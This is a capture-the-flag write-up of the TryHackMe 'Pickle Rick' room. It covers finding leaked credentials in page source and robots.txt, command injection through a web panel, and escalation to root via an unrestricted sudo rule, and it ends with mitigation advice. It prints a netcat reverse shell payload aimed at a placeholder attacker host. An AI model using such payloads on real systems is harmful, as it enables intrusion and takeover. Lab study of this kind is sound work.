# Pickle Rick: Credential Discovery to Root via Command Injection

**Category:** Web (Info Disclosure / Command Injection) / Linux Privilege Escalation | **Difficulty:** Easy | **Date:** December 2026
**Source:** [Pickle Rick (TryHackMe)](https://tryhackme.com/room/picklerick) — a Rick and Morty themed CTF room

## Overview

| | |
|---|---|
| **Target IP** | 10.82.144.234 |
| **Attacker IP** | Kali Linux (AttackBox) |
| **OS** | Ubuntu Linux |
| **Services** | SSH (22, OpenSSH 8.2p1), HTTP (80, Apache 2.4.41) |
| **Goal** | Collect three hidden "ingredients" scattered across the filesystem to complete Rick's potion |

This room is built around a classic three-flag format disguised as a Rick and Morty storyline. The path to root combined page-source credential leakage, a `robots.txt` password disclosure, directory brute-forcing, authenticated OS command injection, and a trivially permissive `sudo` rule.

## Tools Used

`rustscan` • `nmap` • Browser DevTools (view-source) • `dirsearch` • `nc` / `rlwrap` • Python `pty` module • `sudo`

## Methodology

### 1. Network Reconnaissance

A fast initial scan with `rustscan` identified two open ports, immediately followed by its built-in `nmap` script phase confirming the services:

```
Open 10.82.144.234:22
Open 10.82.144.234:80
```

![rustscan identifying open ports 22 and 80](assets-picklerick/screenshot-01.png)
*rustscan -a — ports 22 (SSH) and 80 (HTTP) discovered*

A full service/version scan (`nmap -p 22,80 -sCV -T4 -Pn -n`) confirmed OpenSSH 8.2p1 and Apache 2.4.41, with an HTTP title that was the first narrative clue: **"Rick is sup4r cool."**

![nmap service scan confirming Apache and SSH versions](assets-picklerick/screenshot-02.png)
*nmap -sCV — Apache 2.4.41 (Ubuntu) on port 80, http-title: "Rick is sup4r cool"*

### 2. Credential Leakage in the Page Source

The rendered home page presented an in-character message from Rick asking "Morty" to log into his computer to retrieve secret ingredients, but gave no visible login details.

![Rendered home page with the in-character "Help Morty!" story](assets-picklerick/screenshot-04.png)
*The styled front page tells the Rick and Morty story and hints at a login requirement*

Viewing the page source (`view-source:`), however, revealed an HTML comment left in by the developer — a classic information-disclosure mistake:

```html
<!--
  Note to self, remember username!
  Username: R1ckRul3s
-->
```

![HTML source revealing a leaked username in a comment](assets-picklerick/screenshot-03.png)
*view-source — an HTML comment leaks the username "R1ckRul3s"*

### 3. Password Disclosure via robots.txt

With a valid username in hand, `robots.txt` was checked next — a common place for forgotten, unintentionally indexed content. It returned a single line:

```
Wubbalubbadubdub
```

![robots.txt disclosing a password string](assets-picklerick/screenshot-05.png)
*/robots.txt — discloses "Wubbalubbadubdub", Rick's catchphrase, as a candidate password*

### 4. Directory Enumeration

`dirsearch` against the web root confirmed a login page and several supporting paths:

```
200  /assets/
301  /assets  → /assets/
200  /index.html
200  /login.php
200  /robots.txt
403  /server-status
```

![dirsearch results revealing login.php and other paths](assets-picklerick/screenshot-06.png)
*dirsearch — /login.php located, confirming where the leaked credentials should be used*

### 5. Authentication and Command Injection

The credentials `R1ckRul3s` / `Wubbalubbadubdub` authenticated successfully at `/login.php`, redirecting to a **"Command Panel"** (`portal.php`) — a web-based terminal that accepts arbitrary input and executes it server-side.

![Authenticated access to the Command Panel at portal.php](assets-picklerick/screenshot-07.png)
*portal.php — an authenticated "Command Panel" that executes submitted input as OS commands*

This panel is effectively a built-in, intentional **OS command injection** point. A reverse shell payload was submitted to call back to a netcat listener set up beforehand:

```bash
# Attacker machine
rlwrap nc -lvnp 1234
```

```
# Command Panel input
nc -e /bin/sh <attacker-ip> 1234
```

The listener caught the callback immediately as `www-data`.

![Reverse shell listener receiving a connection from the target](assets-picklerick/screenshot-08.png)
*rlwrap nc -lvnp 1234 — reverse shell connection received from the Command Panel injection*

### 6. Shell Stabilization and First Ingredient

The raw shell lacked job control; after confirming Python 3 was available, a proper TTY was spawned:

```bash
which python3 python
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Enumerating the web root (`/var/www/html`) immediately revealed the first flag file:

```
www-data@ip-10-82-144-234:/var/www/html$ cat Sup3rS3cretPickl3Ingred.txt
mr. meeseek hair
```

A second file, `clue.txt`, hinted at the next step: *"Look around the file system for the other ingredient."*

![Spawning a TTY and reading the first secret ingredient](assets-picklerick/screenshot-09.png)
*python3 pty.spawn stabilizes the shell; Sup3rS3cretPickl3Ingred.txt yields ingredient #1: "mr. meeseek hair"*

### 7. Filesystem Enumeration and Second Ingredient

Following the clue, the filesystem was explored outside the web root. Two user home directories existed: `rick` and `ubuntu`. The `rick` directory was world-writable and contained a loosely-permissioned file with the second ingredient:

```
www-data@ip-10-82-144-234:/home/rick$ cat 'second ingredients'
1 jerry tear
```

![Exploring /home and retrieving the second ingredient from rick's home directory](assets-picklerick/screenshot-10.png)
*cat 'second ingredients' — ingredient #2: "1 jerry tear", found in /home/rick with no access restriction*

### 8. Privilege Escalation via Unrestricted sudo

Checking the current user's `sudo` permissions revealed the simplest possible misconfiguration:

```
www-data@ip-10-82-144-234://$ sudo -l
User www-data may run the following commands on ip-10-82-144-234:
    (ALL) NOPASSWD: ALL
```

With `www-data` able to run **any command as any user with no password**, privilege escalation was immediate:

```bash
sudo su root
```

```
root@ip-10-82-144-234:/# id
uid=0(root) gid=0(root) groups=0(root)
```

![sudo -l reveals unrestricted NOPASSWD ALL, exploited for a root shell](assets-picklerick/screenshot-12.png)
*sudo -l shows (ALL) NOPASSWD: ALL for www-data; sudo su root grants an immediate root shell*

### 9. Final Ingredient and Root Flag

With a root shell established, `/root` contained the final ingredient:

```
root@ip-10-82-144-234:~# cat 3rd.txt
3rd ingredients: fleeb juice
```

![Root shell confirmed and the third ingredient retrieved from /root](assets-picklerick/screenshot-11.png)
*Root access confirmed (uid=0); 3rd.txt in /root yields the final ingredient: "fleeb juice"*

With all three ingredients collected — **mr. meeseek hair**, **1 jerry tear**, and **fleeb juice** — the room's objective was complete.

![TryHackMe room marked 100% complete](assets-picklerick/screenshot-13.png)
*Pickle Rick — room completed at 100%*

## Key Takeaways

- HTML comments and client-visible source are not private; leaving credentials or internal notes in markup is a common and easily avoidable leak.
- `robots.txt` is written for search engine crawlers, not for keeping content secret — anything placed there should be assumed public.
- A web "command panel" that executes raw user input is functionally identical to an OS command injection vulnerability, whether intentional or not.
- `sudo -l` should always be one of the first checks after gaining any shell — an unrestricted `NOPASSWD: ALL` entry is an instant, zero-effort path to root.

## Mitigation and Prevention

**Information disclosure**
- Strip all developer comments, especially anything resembling credentials or internal notes, before deploying to production.
- Audit `robots.txt` and any other "hidden" files for sensitive content; assume everything served by the web server is public.

**Command injection**
- Never build a feature that executes raw user-submitted strings as shell commands. If remote command execution is genuinely required, use a strict allowlist of commands and arguments, and run it in an isolated, unprivileged sandbox.
- Apply input validation and output encoding consistently across every user-facing form field.

**Privilege escalation / sudo hardening**
- Replace `(ALL) NOPASSWD: ALL` with the minimum set of specific binaries a service account actually needs.
- Require a password for `sudo` wherever feasible, and avoid `NOPASSWD` entirely for accounts reachable from the web tier.
- Regularly audit `/etc/sudoers` and `/etc/sudoers.d/` across all hosts for overly permissive entries.

**General hardening**
- Run the web application under a dedicated low-privilege account with a restricted home directory and no interactive shell.
- Fix file and directory permissions so that sensitive files are never world-writable or world-readable by default (`chmod 750` and ownership checks).
- Enable centralized logging and alerting on `sudo` usage and unexpected outbound connections from web server processes.

## Conclusion

Pickle Rick is a straightforward but instructive chain: a leaked username in an HTML comment, a leaked password in `robots.txt`, and a web panel that executes arbitrary commands combined to grant an initial foothold, while an unrestricted `sudo` rule turned that foothold into instant root. None of these issues required any custom exploit code — each is a well-known, independently preventable misconfiguration, and fixing any single one would have stopped the chain.
